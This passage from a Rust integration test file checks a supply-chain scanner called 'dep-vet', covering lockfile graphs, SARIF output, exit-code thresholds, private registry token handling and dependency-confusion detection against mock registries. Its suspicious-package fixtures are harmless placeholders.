            .any(|edge| edge["from"] == "" && edge["to"] == "node_modules/a"),
        "{value}"
    );
    assert!(
        edges
            .iter()
            .any(|edge| edge["kind"] == "dev" && edge["to"] == "node_modules/d"),
        "{value}"
    );
    let root_b = value["nodes"]
        .as_array()
        .unwrap()
        .iter()
        .find(|node| node["path"] == "node_modules/b")
        .unwrap();
    assert_eq!(root_b["version"], "1.0.0");
}

#[test]
fn tree_notes_optional_dependencies_that_are_absent() {
    let directory = tempfile::tempdir().unwrap();
    let lock = write_lockfile(
        &directory,
        r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {"dependencies": {"a": "^1"}},
            "node_modules/a": {
              "version": "1.0.0",
              "optionalDependencies": {"native": "^1"}
            }
          }
        }"#,
    );

    let output = dep_vet()
        .args(["tree", lock.to_str().unwrap(), "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["unresolved"]
            .as_array()
            .unwrap()
            .iter()
            .any(|item| item.as_str().unwrap().contains("native")),
        "{value}"
    );
}

#[test]
fn tree_prints_a_human_graph_without_network() {
    let directory = tempfile::tempdir().unwrap();
    let lock = write_lockfile(
        &directory,
        r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {"dependencies": {"a": "^1"}},
            "node_modules/a": {"version": "1.0.0", "dependencies": {"b": "^1"}},
            "node_modules/b": {"version": "1.0.0"}
          }
        }"#,
    );

    dep_vet()
        .args(["tree", lock.to_str().unwrap()])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("a@1.0.0"))
        .stdout(predicate::str::contains("b@1.0.0").not());
    dep_vet()
        .args(["tree", lock.to_str().unwrap(), "--depth", "2"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("b@1.0.0"));
    dep_vet()
        .args(["tree", lock.to_str().unwrap(), "--level", "all"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("b@1.0.0"));
    dep_vet()
        .args(["tree", lock.to_str().unwrap(), "--all"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("b@1.0.0"));
}

#[test]
fn tree_reads_a_cargo_lock_without_network() {
    let directory = tempfile::tempdir().unwrap();
    let lock = directory.path().join("Cargo.lock");
    std::fs::write(
        &lock,
        r#"version = 4

[[package]]
name = "app"
version = "0.1.0"
dependencies = ["left"]

[[package]]
name = "left"
version = "1.0.0"
source = "registry+https://github.com/rust-lang/crates.io-index"
dependencies = ["shared"]

[[package]]
name = "shared"
version = "3.0.0"
source = "registry+https://github.com/rust-lang/crates.io-index"
"#,
    )
    .unwrap();

    dep_vet()
        .args(["tree", lock.to_str().unwrap()])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("app@0.1.0"))
        .stdout(predicate::str::contains("left@1.0.0"))
        .stdout(predicate::str::contains("shared@3.0.0").not());
    dep_vet()
        .args(["tree", lock.to_str().unwrap(), "--all"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("app@0.1.0"))
        .stdout(predicate::str::contains("left@1.0.0"))
        .stdout(predicate::str::contains("shared@3.0.0"));
}

#[test]
fn tree_exits_three_when_an_entry_has_no_version() {
    let directory = tempfile::tempdir().unwrap();
    let lock = directory.path().join("package-lock.json");
    std::fs::write(
        &lock,
        r#"{
            "lockfileVersion": 3,
            "packages": {
                "": {"dependencies": {"a": "^1"}},
                "node_modules/a": {"version": "1.0.0"},
                "node_modules/broken": {"resolved": "git+https://example.test/repo.git"}
            }
        }"#,
    )
    .unwrap();
    dep_vet()
        .args(["tree", lock.to_str().unwrap()])
        .assert()
        .code(3)
        .stdout(predicate::str::contains("missing version"));
}

#[test]
fn tree_refuses_a_lockfile_it_cannot_graph_yet() {
    let directory = tempfile::tempdir().unwrap();
    let lock = directory.path().join("Cargo.lock");
    std::fs::write(&lock, "version = 3\n").unwrap();

    dep_vet()
        .args(["tree", lock.to_str().unwrap()])
        .assert()
        .code(3);
}

fn sarif_registry() -> MockRegistry {
    let package = PackageFixture {
        scripts: r#"{"postinstall":"node setup.js"}"#,
        ..PackageFixture::clean("pkg-a")
    };
    let mut routes = HashMap::new();
    routes.insert(package.route(), (200, package.to_json()));
    MockRegistry::start(routes)
}

#[test]
fn audit_emits_sarif_for_github_code_scanning() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("pkg-a", "1.0.0")]));
    let registry = sarif_registry();

    let output = registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json", "--format", "sarif"])
        .assert()
        .code(1)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["version"], "2.1.0");
    assert_eq!(value["runs"][0]["tool"]["driver"]["name"], "dep-vet");
    let results = value["runs"][0]["results"].as_array().unwrap();
    let install = results
        .iter()
        .find(|result| result["ruleId"] == "install-scripts")
        .expect("install script finding is a SARIF result");
    assert_eq!(install["level"], "warning");
    assert_eq!(
        install["locations"][0]["physicalLocation"]["artifactLocation"]["uri"],
        "package-lock.json"
    );
    assert_eq!(install["properties"]["package"], "pkg-a");
    assert_eq!(install["properties"]["version"], "1.0.0");
    assert_eq!(install["properties"]["confidence"], "high");
    let rules = value["runs"][0]["tool"]["driver"]["rules"]
        .as_array()
        .unwrap();
    let rule = rules
        .iter()
        .find(|rule| rule["id"] == "install-scripts")
        .unwrap_or_else(|| panic!("no install-scripts rule: {value}"));
    assert_eq!(rule["defaultConfiguration"]["level"], "warning");
    // GitHub code scanning buckets an alert by this score, not by `level`.
    let score: f64 = rule["properties"]["security-severity"]
        .as_str()
        .unwrap_or_else(|| panic!("no security-severity on the rule: {rule}"))
        .parse()
        .unwrap();
    assert!(
        (4.0..7.0).contains(&score),
        "a WARN finding must land in GitHub's medium band, got {score}"
    );
}

#[test]
fn audit_writes_sarif_to_a_file_and_keeps_the_exit_code() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("pkg-a", "1.0.0")]));
    let registry = sarif_registry();

    registry
        .command()
        .current_dir(repo.path())
        .args([
            "audit",
            "package-lock.json",
            "--format",
            "sarif",
            "-o",
            "results.sarif",
        ])
        .assert()
        .code(1)
        .stdout(predicate::str::is_empty());
    let body = std::fs::read_to_string(repo.path().join("results.sarif")).unwrap();
    let value: serde_json::Value = serde_json::from_str(&body).unwrap();
    assert_eq!(value["version"], "2.1.0");
}

#[test]
fn json_and_sarif_formats_cannot_be_combined() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("pkg-a", "1.0.0")]));

    dep_vet()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json", "--json", "--format", "sarif"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("cannot be used with"));
}

#[test]
fn audit_reports_the_path_that_reaches_a_transitive_package() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("package-lock.json"),
        r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {"dependencies": {"pkg-a": "^1"}},
            "node_modules/pkg-a": {"version": "1.0.0", "dependencies": {"pkg-b": "^1"}},
            "node_modules/pkg-b": {"version": "1.0.0"}
          }
        }"#,
    )
    .unwrap();

    let a = PackageFixture::clean("pkg-a");
    let b = PackageFixture::clean("pkg-b");
    let mut routes = HashMap::new();
    routes.insert(a.route(), (200, a.to_json()));
    routes.insert(b.route(), (200, b.to_json()));
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "package-lock.json", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let packages = value["packages"].as_array().unwrap();
    let a = packages
        .iter()
        .find(|package| package["name"] == "pkg-a")
        .unwrap();
    let b = packages
        .iter()
        .find(|package| package["name"] == "pkg-b")
        .unwrap();
    assert_eq!(a["dependency_paths"], serde_json::json!([["pkg-a@1.0.0"]]));
    assert_eq!(
        b["dependency_paths"],
        serde_json::json!([["pkg-a@1.0.0", "pkg-b@1.0.0"]])
    );
}

#[test]
fn clean_package_exits_zero() {
    let package = PackageFixture::clean("clean-pkg");
    let registry = registry_with(&[package], Some(500_000));

    registry
        .command()
        .args(["npm", "clean-pkg"])
        .assert()
        .success()
        .code(0)
        .stdout(predicate::str::contains("INFO (exit 0)"))
        .stdout(predicate::str::contains("no findings"))
        .stdout(predicate::str::contains("500,000/week"));
}

#[test]
fn fresh_package_with_install_scripts_exits_two() {
    let package = PackageFixture {
        created_days_ago: 1,
        published_days_ago: 1,
        scripts: r#"{"postinstall":"node setup.js"}"#,
        publisher: "mallory",
        maintainers: &["alice"],
        ..PackageFixture::clean("evil-pkg")
    };
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["npm", "evil-pkg"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("HIGH (exit 2)"))
        .stdout(predicate::str::contains("runs code during npm install"))
        .stdout(predicate::str::contains("postinstall: node setup.js"))
        .stdout(predicate::str::contains(
            "published by a user who is not a maintainer",
        ));
}

#[test]
fn fail_on_high_lets_a_warning_pass() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("warn-pkg", "1.0.0")]),
    );
    let package = PackageFixture {
        scripts: r#"{"preinstall":"node before.js"}"#,
        ..PackageFixture::clean("warn-pkg")
    };
    let registry = registry_with(&[package], None);

    // The default threshold keeps the historical exit codes.
    registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("WARN (exit 1)"));

    // With --fail-on high the same warning passes, and the JSON envelope
    // agrees with the process exit code instead of contradicting it.
    let output = registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json", "--json", "--fail-on", "high"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["verdict"], "warn");
    assert_eq!(value["exit_code"], 0);

    // A single-package check honours the same flag in the human report.
    registry
        .command()
        .args(["npm", "warn-pkg", "--fail-on", "high"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("WARN (exit 0)"));
}

#[test]
fn fail_on_high_still_fails_on_a_high_finding() {
    let package = PackageFixture {
        created_days_ago: 1,
        published_days_ago: 1,
        scripts: r#"{"postinstall":"node setup.js"}"#,
        publisher: "mallory",
        maintainers: &["alice"],
        ..PackageFixture::clean("high-pkg")
    };
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["npm", "high-pkg", "--fail-on", "high"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("HIGH (exit 2)"));
}

#[test]
fn fail_on_info_fails_a_lone_info_finding() {
    let package = PackageFixture {
        repository: None,
        ..PackageFixture::clean("quiet-pkg")
    };
    let registry = registry_with(&[package], None);

    // A missing repository is INFO, so the default threshold passes.
    registry
        .command()
        .args(["npm", "quiet-pkg"])
        .assert()
        .code(0);

    registry
        .command()
        .args(["npm", "quiet-pkg", "--fail-on", "info"])
        .assert()
        .code(1);
}

#[test]
fn fail_on_is_rejected_where_it_cannot_change_the_exit_code() {
    let package = PackageFixture::clean("guard-pkg");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args([
            "guard",
            "--fail-on",
            "high",
            "--check",
            "--",
            "npm i guard-pkg",
        ])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("--fail-on applies to"));

    // The explicit default is still an explicit request: a wrapper that always
    // passes `--fail-on "$LEVEL"` must not behave differently per value.
    registry
        .command()
        .args([
            "guard",
            "--fail-on",
            "warn",
            "--check",
            "--",
            "npm i guard-pkg",
        ])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("--fail-on applies to"));

    // `watch` never exits with a verdict, so the flag would only change the
    // printed line. Refuse it there too.
    registry
        .command()
        .args(["watch", "--fail-on", "high", "package-lock.json"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("--fail-on applies to"));
}

#[test]
fn fail_on_reaches_the_written_file_and_sarif() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("warn-pkg", "1.0.0")]),
    );
    let package = PackageFixture {
        scripts: r#"{"preinstall":"node before.js"}"#,
        ..PackageFixture::clean("warn-pkg")
    };
    let registry = registry_with(&[package], None);

    // `-o` writes the report; its exit_code must match the process.
    let written = repo.path().join("report.json");
    registry
        .command()
        .current_dir(repo.path())
        .args([
            "audit",
            "package-lock.json",
            "--json",
            "--fail-on",
            "high",
            "-o",
            written.to_str().unwrap(),
        ])
        .assert()
        .code(0);
    let value: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&written).unwrap()).unwrap();
    assert_eq!(value["exit_code"], 0);
    assert_eq!(value["verdict"], "warn");

    // SARIF's invocation carries the same code.
    registry
        .command()
        .current_dir(repo.path())
        .args([
            "audit",
            "package-lock.json",
            "--format",
            "sarif",
            "--fail-on",
            "high",
        ])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("\"exitCode\": 0"));
}

#[test]
fn jobs_must_be_a_sane_number() {
    let package = PackageFixture::clean("jobs-pkg");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["npm", "jobs-pkg", "--jobs", "0"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("jobs must be at least 1"));

    registry
        .command()
        .args(["npm", "jobs-pkg", "--jobs", "33"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("jobs is capped at 32"));

    // Only the commands that fan out read the environment; one that does
    // must say what is wrong.
    registry
        .command_with(&[("DEPVET_JOBS", "many")])
        .args(["guard", "--check", "--", "npm i jobs-pkg"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("DEPVET_JOBS is not a number"));

    // A command that never fans out ignores the variable instead of failing.
    registry
        .command_with(&[("DEPVET_JOBS", "many")])
        .args(["npm", "jobs-pkg"])
        .assert()
        .code(0);

    // The flag wins over a broken environment value.
    registry
        .command_with(&[("DEPVET_JOBS", "many")])
        .args(["guard", "--check", "--jobs", "2", "--", "npm i jobs-pkg"])
        .assert()
        .code(0);
}

#[test]
fn one_job_still_audits_and_keeps_lockfile_order() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("first-pkg", "1.0.0"), ("second-pkg", "1.0.0")]),
    );
    let registry = registry_with(
        &[
            PackageFixture::clean("first-pkg"),
            PackageFixture::clean("second-pkg"),
        ],
        None,
    );

    let output = registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json", "--json", "--jobs", "1"])
        .env("DEPVET_NO_CACHE", "1")
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let names: Vec<&str> = value["packages"]
        .as_array()
        .unwrap()
        .iter()
        .map(|package| package["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, ["first-pkg", "second-pkg"]);
}

#[cfg(unix)]
#[test]
fn a_closed_stdout_pipe_does_not_panic() {
    use std::process::{Command as Process, Stdio};
    let mut child = Process::new(env!("CARGO_BIN_EXE_dep-vet"))
        .args(["man", "--roff"])
        .env("NO_COLOR", "1")
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    // Close the read end immediately: the child's first write gets EPIPE.
    drop(child.stdout.take());
    let status = child.wait().unwrap();
    assert_ne!(
        status.code(),
        Some(101),
        "a broken pipe panicked instead of preserving the exit code"
    );
}

#[test]
fn fix_exits_three_on_a_lock_entry_it_could_not_read() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        r#"{
            "name": "app",
            "lockfileVersion": 3,
            "packages": {
                "": { "name": "app" },
                "node_modules/a-pkg": { "version": "1.0.0" },
                "node_modules/gitdep": { "resolved": "git+https://example.test/repo.git" }
            }
        }"#,
    );
    let registry = registry_with(&[PackageFixture::clean("a-pkg")], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["fix", "package-lock.json"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("no version"));
}

#[test]
fn proxy_environment_variables_cannot_bypass_the_dns_filter() {
    let registry = registry_with(&[PackageFixture::clean("plain-pkg")], None);
    registry
        .command_with(&[
            ("HTTP_PROXY", "http://127.0.0.1:1"),
            ("HTTPS_PROXY", "http://127.0.0.1:1"),
            ("ALL_PROXY", "http://127.0.0.1:1"),
        ])
        // A host's NO_PROXY often contains 127.0.0.1 and would hide the bug.
        .env_remove("NO_PROXY")
        .env_remove("no_proxy")
        .args(["npm", "plain-pkg"])
        .assert()
        .code(0);
}

#[test]
fn a_routed_scope_is_fetched_privately_and_probed_without_a_token() {
    let private = registry_with(&[PackageFixture::clean("@acme/lib")], None);
    let public = registry_with(&[PackageFixture::clean("plain-pkg")], None);

    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("@acme/lib", "1.0.0"), ("plain-pkg", "1.0.0")]),
    );
    repo.write(
        ".depvet.toml",
        &format!(
            "[[registries]]\necosystem = \"npm\"\nmatch = \"@acme\"\nurl = \"{}\"\n",
            private.base
        ),
    );
    // The token lives in the per-user file, never in the repository.
    let home = tempfile::tempdir().unwrap();
    let config_dir = home.path().join(".config").join("dep-vet");
    std::fs::create_dir_all(&config_dir).unwrap();
    std::fs::write(
        config_dir.join("registries.toml"),
        format!(
            "[[registries]]\necosystem = \"npm\"\nmatch = \"@acme\"\nurl = \"{}\"\nauth = \"env:DEPVET_TEST_TOKEN\"\n",
            private.base
        ),
    )
    .unwrap();

    private
        .command_with(&[
            ("DEPVET_REGISTRY_BASE", public.base.as_str()),
            ("DEPVET_PUBLIC_REGISTRY_BASE", public.base.as_str()),
            (
                "DEPVET_DOWNLOADS_BASE",
                &format!("{}/downloads", public.base),
            ),
            ("HOME", home.path().to_str().unwrap()),
            ("DEPVET_TEST_TOKEN", "s3cret"),
        ])
        .current_dir(repo.path())
        .args(["audit", "package-lock.json", "--json", "--jobs", "1"])
        .assert()
        .code(0);

    let routed: Vec<RecordedRequest> = private
        .recorded()
        .into_iter()
        .filter(|request| request.path.contains("@acme"))
        .collect();
    assert_eq!(routed.len(), 1, "the packument came from the wrong host");
    let authorization = routed[0]
        .headers
        .iter()
        .find(|(name, _)| name == "authorization")
        .map(|(_, value)| value.as_str());
    assert_eq!(authorization, Some("Bearer s3cret"));

    // The public registry must not learn the private name, not even for a
    // download count the private package cannot have.
    // The only public request that may carry the routed name is the
    // dependency-confusion probe, unauthenticated and never a download query.
    let public_requests = public.recorded();
    let probe: Vec<&RecordedRequest> = public_requests
        .iter()
        .filter(|request| request.path.contains("acme"))
        .collect();
    assert_eq!(probe.len(), 1, "expected exactly one unauthenticated probe");
    assert!(
        probe
            .iter()
            .all(|request| !request.path.starts_with("/downloads")),
        "the public download API was asked about a private name"
    );
    assert!(
        probe
            .iter()
            .flat_map(|request| request.headers.iter())
            .all(|(name, _)| name != "authorization"),
        "the probe carried the private token"
    );

    // A public package in the same run carries no token.
    let public_packument = public
        .recorded()
        .into_iter()
        .find(|request| request.path.contains("plain-pkg"))
        .expect("the public package was not fetched");
    assert!(
        public_packument
            .headers
            .iter()
            .all(|(name, _)| name != "authorization"),
        "the private token was sent to the public registry"
    );
}

#[test]
fn a_routed_name_that_exists_publicly_is_a_dependency_confusion_high() {
    let private = registry_with(&[PackageFixture::clean("@acme/lib")], None);
    let mut routes = HashMap::new();
    // The public registry has the same name at a higher version.
    routes.insert(
        "/@acme%2Flib".to_string(),
        (
            200,
            r#"{"name":"@acme/lib","dist-tags":{"latest":"2.0.0"},"versions":{"1.0.0":{},"2.0.0":{}}}"#
                .to_string(),
        ),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let public = MockRegistry::start(routes);

    let repo = Repo::new();
    let home = tempfile::tempdir().unwrap();
    let config_dir = home.path().join(".config").join("dep-vet");
    std::fs::create_dir_all(&config_dir).unwrap();
    std::fs::write(
        config_dir.join("registries.toml"),
        format!(
            "[[registries]]\necosystem = \"npm\"\nmatch = \"@acme\"\nurl = \"{}\"\n",
            private.base
        ),
    )
    .unwrap();

    let output = private
        .command_with(&[
            ("HOME", home.path().to_str().unwrap()),
            ("DEPVET_REGISTRY_BASE", public.base.as_str()),
            ("DEPVET_PUBLIC_REGISTRY_BASE", public.base.as_str()),
            (
                "DEPVET_DOWNLOADS_BASE",
                &format!("{}/downloads", public.base),
            ),
        ])
        .current_dir(repo.path())
        .args(["npm", "@acme/lib", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let finding = value["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|finding| finding["id"] == "dependency-confusion")
        .expect("the confusion finding");
    assert_eq!(finding["severity"], "high");
    assert!(public.requests().iter().any(|path| path == "/@acme%2Flib"));
}

#[test]
fn a_routed_pypi_name_is_read_from_the_simple_index_and_probed() {
    let mut routes = HashMap::new();
    routes.insert(
        "/internal-pkg/".to_string(),
        (
            200,
            r#"{"meta":{"api-version":"1.1"},"name":"internal-pkg",
                "versions":["0.9.0","1.0.0"],
                "files":[
                  {"filename":"internal_pkg-0.9.0-py3-none-any.whl","url":"https://index/0.whl"},
                  {"filename":"internal_pkg-1.0.0.tar.gz","url":"https://index/1.tar.gz",
                   "upload-time":"2025-06-01T00:00:00Z"}
                ]}"#
            .to_string(),
        ),
    );
    let private = MockRegistry::start(routes);

    let mut public_routes = HashMap::new();
    public_routes.insert(
        "/pypi/internal-pkg/json".to_string(),
        (
            200,
            r#"{"info":{"name":"internal-pkg","version":"2.0.0"},"releases":{"1.0.0":[],"2.0.0":[]}}"#.to_string(),
        ),
    );
    public_routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let public = MockRegistry::start(public_routes);

    let repo = Repo::new();
    repo.write(
        ".depvet.toml",
        &format!(
            "[[registries]]\necosystem = \"pypi\"\nmatch = \"internal-pkg\"\nurl = \"{}\"\n",
            private.base
        ),
    );

    let output = private
        .command_with(&[
            // A mirror is the default lookup, but the confusion probe must
            // ask public PyPI, not this mirror.
            ("DEPVET_PYPI_BASE", private.base.as_str()),
            ("DEPVET_PUBLIC_PYPI_BASE", public.base.as_str()),
            ("DEPVET_OSV_BASE", public.base.as_str()),
            // The simple index needs no insecure gate beyond the test's own.
            ("DEPVET_ALLOW_INSECURE_BASES", "1"),
        ])
        .current_dir(repo.path())
        .args(["pypi", "internal-pkg==1.0.0", "--json", "--config"])
        .arg(repo.path().join(".depvet.toml"))
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["version"], "1.0.0");
    assert!(
        value["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|finding| finding["id"] == "build-from-source"),
        "an sdist-only release is reported"
    );
    assert_eq!(value["findings"][0]["id"], "dependency-confusion");
    assert_eq!(value["findings"][0]["severity"], "high");

    let index_request = private
        .recorded()
        .into_iter()
        .find(|request| request.path == "/internal-pkg/")
        .expect("the simple index was not read");
    assert!(
        index_request
            .headers
            .iter()
            .any(|(name, value)| name == "accept" && value.contains("pypi.simple.v1+json")),
        "the request did not ask for the JSON representation"
    );
}

#[test]
fn an_npmrc_scope_route_is_honoured_after_explicit_config() {
    let private = registry_with(&[PackageFixture::clean("@acme/lib")], None);
    let public = registry_with(&[], None);
    let home = tempfile::tempdir().unwrap();

    let repo = Repo::new();
    std::fs::write(
        home.path().join(".npmrc"),
        format!("@acme:registry={}\n//x/:_authToken=ignored\n", private.base),
    )
    .unwrap();

    private
        .command_with(&[
            ("DEPVET_NO_NPMRC", "0"),
            ("HOME", home.path().to_str().unwrap()),
            ("DEPVET_REGISTRY_BASE", public.base.as_str()),
            ("DEPVET_PUBLIC_REGISTRY_BASE", public.base.as_str()),
            (
                "DEPVET_DOWNLOADS_BASE",
                &format!("{}/downloads", public.base),
            ),
        ])
        .current_dir(repo.path())
        .args(["npm", "@acme/lib", "--json"])
        .assert()
        .code(0);

    assert!(
        private.requests().iter().any(|path| path.contains("@acme")),
        "the npmrc scope route was not used"
    );
    // The token in npmrc is never read, so no request carries one.
    assert!(
        private
            .recorded()
            .iter()
            .flat_map(|request| request.headers.iter())
            .all(|(name, _)| name != "authorization")
    );
}

#[test]
fn pip_index_url_replaces_pypi_for_py_name_lookups() {
    let mut routes = HashMap::new();
    routes.insert(
        "/demo-pkg/".to_string(),
        (
            200,
            r#"{"meta":{"api-version":"1.1"},"name":"demo-pkg","versions":["1.0.0"],
                "files":[{"filename":"demo_pkg-1.0.0-py3-none-any.whl","url":"https://index/1.whl"}]}"#
                .to_string(),
        ),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let index = MockRegistry::start(routes);

    index
        .command_with(&[
            ("DEPVET_NO_PIP_CONFIG", "0"),
            ("PIP_INDEX_URL", &format!("{}/", index.base)),
        ])
        // The override would hide the pip setting; drop it for this run.
        .env_remove("DEPVET_PYPI_BASE")
        .args(["pypi", "demo-pkg", "--json"])
        .assert()
        .code(0);

    assert!(
        index.requests().iter().any(|path| path == "/demo-pkg/"),
        "pip's index was not used"
    );
}

#[test]
fn every_pip_index_is_tried_in_order() {
    let missing = MockRegistry::start(HashMap::from([(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    )]));
    let mut routes = HashMap::new();
    routes.insert(
        "/demo-pkg/".to_string(),
        (
            200,
            r#"{"meta":{"api-version":"1.1"},"name":"demo-pkg","versions":["1.0.0"],
                "files":[{"filename":"demo_pkg-1.0.0-py3-none-any.whl","url":"https://index/1.whl"}]}"#
                .to_string(),
        ),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let found = MockRegistry::start(routes);

    found
        .command_with(&[
            ("DEPVET_NO_PIP_CONFIG", "0"),
            ("PIP_INDEX_URL", format!("{}/", missing.base).as_str()),
            ("PIP_EXTRA_INDEX_URL", format!("{}/", found.base).as_str()),
        ])
        .env_remove("DEPVET_PYPI_BASE")
        .args(["pypi", "demo-pkg", "--json"])
        .assert()
        .code(0);

    assert!(
        found.requests().iter().any(|path| path == "/demo-pkg/"),
        "the extra index was not consulted"
    );
    assert!(
        missing.requests().iter().any(|path| path == "/demo-pkg/"),
        "the primary index was skipped"
    );
}

#[test]
fn a_private_default_registry_stops_public_download_queries() {
    let private = registry_with(&[PackageFixture::clean("internal-pkg")], None);
    let public = registry_with(&[], None);
    let home = tempfile::tempdir().unwrap();
    // Only the user's own file may replace the default registry.
    std::fs::write(
        home.path().join(".npmrc"),
        format!("registry={}\n", private.base),
    )
    .unwrap();
    let repo = Repo::new();

    private
        .command_with(&[
            ("DEPVET_NO_NPMRC", "0"),
            ("HOME", home.path().to_str().unwrap()),
            // The default registry is the private mirror; downloads must not
            // be asked of the public one for names it cannot know.
            (
                "DEPVET_DOWNLOADS_BASE",
                &format!("{}/downloads", public.base),
            ),
        ])
        .env_remove("DEPVET_REGISTRY_BASE")
        .current_dir(repo.path())
        .args(["npm", "internal-pkg", "--json"])
        .assert()
        .code(0);

    assert!(
        public
            .requests()
            .iter()
            .all(|path| !path.starts_with("/downloads")),
        "a private registry's package names reached the public downloads API"
    );
}

#[test]
fn plan_maven_reads_a_local_reactor_without_the_network() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("pom.xml"),
        r#"<project>
  <groupId>com.example</groupId><artifactId>app</artifactId><version>1.0.0</version>
  <modules><module>core</module></modules>
  <dependencies>
    <dependency><groupId>com.example</groupId><artifactId>core</artifactId><version>1.0.0</version></dependency>
  </dependencies>
</project>"#,
    )
    .unwrap();
    std::fs::create_dir(directory.path().join("core")).unwrap();
    std::fs::write(
        directory.path().join("core/pom.xml"),
        r#"<project>
  <parent><groupId>com.example</groupId><artifactId>app</artifactId><version>1.0.0</version></parent>
  <artifactId>core</artifactId>
</project>"#,
    )
    .unwrap();

    let output = dep_vet()
        .current_dir(directory.path())
        .args(["plan", "maven", "./pom.xml", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let names: Vec<&str> = value["nodes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|node| node["name"].as_str().unwrap())
        .collect();
    assert!(names.contains(&"com.example:core"), "{names:?}");
    assert!(
        value["unresolved"].as_array().unwrap().is_empty(),
        "{}",
        value["unresolved"]
    );
}

#[test]
fn one_repository_gets_one_scorecard_lookup_per_run() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("first-pkg", "1.0.0"), ("second-pkg", "1.0.0")]),
    );
    // Every fixture points at https://github.com/alice/repo, so both packages
    // resolve to the same deps.dev project.
    let registry = registry_with(
        &[
            PackageFixture::clean("first-pkg"),
            PackageFixture::clean("second-pkg"),
        ],
        None,
    );

    registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json", "--jobs", "1"])
        .assert()
        .code(0);

    let lookups = registry
        .requests()
        .iter()
        .filter(|path| path.starts_with("/v3alpha/projects/"))
        .count();
    assert_eq!(lookups, 1, "the same repository was looked up twice");
}

#[test]
fn json_output_is_machine_readable() {
    let package = PackageFixture {
        scripts: r#"{"preinstall":"node before.js"}"#,
        ..PackageFixture::clean("json-pkg")
    };
    let registry = registry_with(&[package], Some(42));

    let output = registry
        .command()
        .args(["npm", "json-pkg", "--json"])
        .assert()
        .code(1)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();

    assert_eq!(value["name"], "json-pkg");
    assert_eq!(value["version"], "1.0.0");
    assert_eq!(value["verdict"], "warn");
